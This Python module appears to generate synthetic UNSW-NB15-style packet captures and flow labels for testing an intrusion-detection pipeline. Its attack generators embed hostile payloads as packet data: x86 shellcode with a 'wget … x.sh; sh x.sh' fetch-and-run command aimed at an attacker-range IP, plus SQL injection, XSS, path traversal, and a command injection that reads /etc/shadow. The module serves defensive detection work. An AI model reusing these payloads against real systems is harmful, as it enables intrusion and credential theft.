"""Small synthetic UNSW-NB15-style pcaps + ground truth, for smoke-testing the packet2vec pipeline only.

Usage: python -m packet2vec.synthetic OUT_DIR [--train 4] [--test 2] [--flows 120] [--seed 0] [--link ethernet|sll]

Writes OUT_DIR/pcaps_train/*.pcap, OUT_DIR/pcaps_test/*.pcap and OUT_DIR/labels/UNSW-NB15_1.csv (raw 49-column
flow records, label 1 for attack flows). Benign hosts use 59.166.0.x, attackers 175.45.176.x, servers 149.171.126.x,
as in UNSW-NB15. The traffic is made up and much easier than the real dataset.
"""
from __future__ import annotations

import argparse
import random
from pathlib import Path

from scapy.all import DNS, DNSQR, IP, TCP, UDP, CookedLinux, Ether, Raw, wrpcap

T0 = 1421927414  # 2015-01-22, the first UNSW-NB15 capture day
WORDS = ["index", "news", "images", "login", "api", "search", "about", "static", "cart", "profile", "help"]


LINK_TYPES = {"ethernet": 1, "sll": 113}  # the real UNSW-NB15 pcaps are Linux cooked captures (sll)


class Gen:
    def __init__(self, rng: random.Random, t: float, link: str = "ethernet"):
        self.link = link
        self.rng = rng
        self.t = t
        self.packets = []
        self.flows = []  # (src, sport, dst, dport, proto, stime, ltime, attack_cat)

    def _tick(self, lo=0.0005, hi=0.02):
        self.t += self.rng.uniform(lo, hi)
        return self.t

    def _pkt(self, src, dst, l4, payload=b""):
        l2 = CookedLinux(pkttype=0, lladdrtype=1, lladdrlen=6, proto=0x0800) if self.link == "sll" else Ether()
        p = l2 / IP(src=src, dst=dst) / l4
        if payload:
            p = p / Raw(payload)
        p.time = self._tick()
        self.packets.append(p)

    def tcp_session(self, src, dst, dport, requests, responses, cat=""):
        sport = self.rng.randint(1025, 65000)
        start = self.t
        seq, ack = self.rng.randint(0, 2**31), self.rng.randint(0, 2**31)
        self._pkt(src, dst, TCP(sport=sport, dport=dport, flags="S", seq=seq))
        self._pkt(dst, src, TCP(sport=dport, dport=sport, flags="SA", seq=ack, ack=seq + 1))
        self._pkt(src, dst, TCP(sport=sport, dport=dport, flags="A", seq=seq + 1, ack=ack + 1))
        seq, ack = seq + 1, ack + 1
        for req, resp in zip(requests, responses):
            self._pkt(src, dst, TCP(sport=sport, dport=dport, flags="PA", seq=seq, ack=ack), req)
            seq += len(req)
            if resp:
                self._pkt(dst, src, TCP(sport=dport, dport=sport, flags="PA", seq=ack, ack=seq), resp)
                ack += len(resp)
        self._pkt(src, dst, TCP(sport=sport, dport=dport, flags="FA", seq=seq, ack=ack))
        self._pkt(dst, src, TCP(sport=dport, dport=sport, flags="FA", seq=ack, ack=seq + 1))
        self.flows.append((src, sport, dst, dport, "tcp", int(start), int(self.t) + 1, cat))

    # --- benign ---------------------------------------------------------------------------------------------
    def http(self, src, dst):
        path = "/" + "/".join(self.rng.sample(WORDS, self.rng.randint(1, 3))) + ".html"
        req = (f"GET {path} HTTP/1.1\r\nHost: www.example{self.rng.randint(1, 9)}.com\r\n"
               f"User-Agent: Mozilla/5.0\r\nAccept: text/html\r\nConnection: keep-alive\r\n\r\n").encode()
        body = "<html><head><title>{0}</title></head><body><p>{1}</p></body></html>".format(
            self.rng.choice(WORDS), " ".join(self.rng.choices(WORDS, k=self.rng.randint(10, 60))))
        resp = (f"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: {len(body)}\r\n\r\n{body}").encode()
        self.tcp_session(src, dst, 80, [req], [resp])

    def smtp(self, src, dst):
        reqs = [b"EHLO client.example.com\r\n", b"MAIL FROM:<alice@example.com>\r\n",
                b"RCPT TO:<bob@example.org>\r\n", b"DATA\r\n",
                ("Subject: " + " ".join(self.rng.choices(WORDS, k=4)) + "\r\n\r\n"
                 + " ".join(self.rng.choices(WORDS, k=40)) + "\r\n.\r\n").encode()]
        resps = [b"250-mail.example.org Hello\r\n", b"250 OK\r\n", b"250 OK\r\n", b"354 End data with .\r\n",
                 b"250 Queued\r\n"]
        self.tcp_session(src, dst, 25, reqs, resps)

    def ssh(self, src, dst):
        n = self.rng.randint(2, 5)
        self.tcp_session(src, dst, 22, [b"SSH-2.0-OpenSSH_6.6\r\n"] + [self.rng.randbytes(self.rng.randint(48, 300))
                                                                      for _ in range(n)],
                         [b"SSH-2.0-OpenSSH_6.6\r\n"] + [self.rng.randbytes(self.rng.randint(48, 300))
                                                         for _ in range(n)])

    def dns(self, src, dst):
        sport = self.rng.randint(1025, 65000)
        start = self.t
        name = f"{self.rng.choice(WORDS)}.example{self.rng.randint(1, 99)}.com"
        qid = self.rng.randint(0, 65535)
        self._pkt(src, dst, UDP(sport=sport, dport=53), bytes(DNS(id=qid, rd=1, qd=DNSQR(qname=name))))
        self._pkt(dst, src, UDP(sport=53, dport=sport), bytes(DNS(id=qid, qr=1, qd=DNSQR(qname=name))))
        self.flows.append((src, sport, dst, 53, "udp", int(start), int(self.t) + 1, ""))

    # --- attacks --------------------------------------------------------------------------------------------
    def exploit(self, src, dst):
        sled = b"\x90" * self.rng.randint(40, 200)
        shell = b"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\xb0\x0b\xcd\x80"
        cmd = b"/bin/sh -c 'wget http://175.45.176.3/x.sh; sh x.sh'\x00"
        self.tcp_session(src, dst, self.rng.choice([445, 139, 21, 111]), [sled + shell + cmd], [b""], "Exploits")

    def web_attack(self, src, dst):
        inj = self.rng.choice(["id=1' OR '1'='1' -- ", "q=<script>alert(document.cookie)</script>",
                               "file=../../../../etc/passwd", "cmd=;cat%20/etc/shadow"])
        req = f"GET /index.php?{inj} HTTP/1.1\r\nHost: target\r\nUser-Agent: sqlmap/1.0\r\n\r\n".encode()
        self.tcp_session(src, dst, 80, [req], [b"HTTP/1.1 500 Internal Server Error\r\n\r\n"], "Exploits")

    def fuzz(self, src, dst):
        junk = [b"GET /" + self.rng.randbytes(self.rng.randint(100, 600)) + b"\r\n\r\n" for _ in range(2)]
        self.tcp_session(src, dst, 80, junk, [b"", b""], "Fuzzers")

    def scan(self, src, dst):
        sport = self.rng.randint(1025, 65000)
        for dport in self.rng.sample(range(1, 1024), self.rng.randint(15, 40)):
            start = self.t
            self._pkt(src, dst, TCP(sport=sport, dport=dport, flags="S", seq=self.rng.randint(0, 2**31),
                                    window=1024), b"")
            self._pkt(dst, src, TCP(sport=dport, dport=sport, flags="RA", seq=0, ack=1))
            self.flows.append((src, sport, dst, dport, "tcp", int(start), int(self.t) + 1, "Reconnaissance"))

    def flood(self, src, dst):
        sport = self.rng.randint(1025, 65000)
        start = self.t
        payload = self.rng.randbytes(64)
        for _ in range(self.rng.randint(30, 60)):
            self._pkt(src, dst, UDP(sport=sport, dport=53), payload)
            self._tick(0.0001, 0.001)
        self.flows.append((src, sport, dst, 53, "udp", int(start), int(self.t) + 1, "DoS"))


def make_file(rng: random.Random, t0: float, n_flows: int, attack_rate: float = 0.12, link: str = "ethernet"):
    g = Gen(rng, t0, link)
    benign = [g.http, g.http, g.http, g.smtp, g.ssh, g.dns, g.dns]
    attacks = [g.exploit, g.web_attack, g.fuzz, g.scan, g.flood]
    for _ in range(n_flows):
        server = f"149.171.126.{rng.randint(1, 9)}"
        if rng.random() < attack_rate:
            rng.choice(attacks)(f"175.45.176.{rng.randint(0, 3)}", server)
        else:
            rng.choice(benign)(f"59.166.0.{rng.randint(0, 9)}", server)
        g._tick(0.01, 0.2)
    return g


def flow_row(src, sport, dst, dport, proto, stime, ltime, cat) -> str:
    row = ["0"] * 49
    row[0], row[1], row[2], row[3], row[4] = src, str(sport), dst, str(dport), proto
    row[5], row[13] = "FIN" if proto == "tcp" else "CON", "-"
    row[28], row[29] = str(stime), str(ltime)
    row[47] = cat
    row[48] = "1" if cat else "0"
    return ",".join(row)


def main(argv=None) -> None:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("out")
    ap.add_argument("--train", type=int, default=4)
    ap.add_argument("--test", type=int, default=2)
    ap.add_argument("--flows", type=int, default=120, help="flows per pcap file")
    ap.add_argument("--seed", type=int, default=0)
    ap.add_argument("--link", choices=sorted(LINK_TYPES), default="ethernet", help="link-layer type of the pcaps")
    a = ap.parse_args(argv)
    rng = random.Random(a.seed)
    out = Path(a.out)
    rows = []
    t = float(T0)
    for split, n in (("pcaps_train", a.train), ("pcaps_test", a.test)):
        d = out / split
        d.mkdir(parents=True, exist_ok=True)
        for i in range(1, n + 1):
            g = make_file(rng, t, a.flows, link=a.link)
            wrpcap(str(d / f"{i}.pcap"), g.packets, linktype=LINK_TYPES[a.link])
            rows.extend(flow_row(*f) for f in g.flows)
            n_att = sum(1 for f in g.flows if f[7])
            print(f"{d / f'{i}.pcap'}: {len(g.packets)} packets, {len(g.flows)} flows ({n_att} attack)")
            t = g.t + 5
    labels = out / "labels"
    labels.mkdir(parents=True, exist_ok=True)
    (labels / "UNSW-NB15_1.csv").write_text("\n".join(rows) + "\n")
    print(f"{labels / 'UNSW-NB15_1.csv'}: {len(rows)} flow records")


if __name__ == "__main__":
    main()
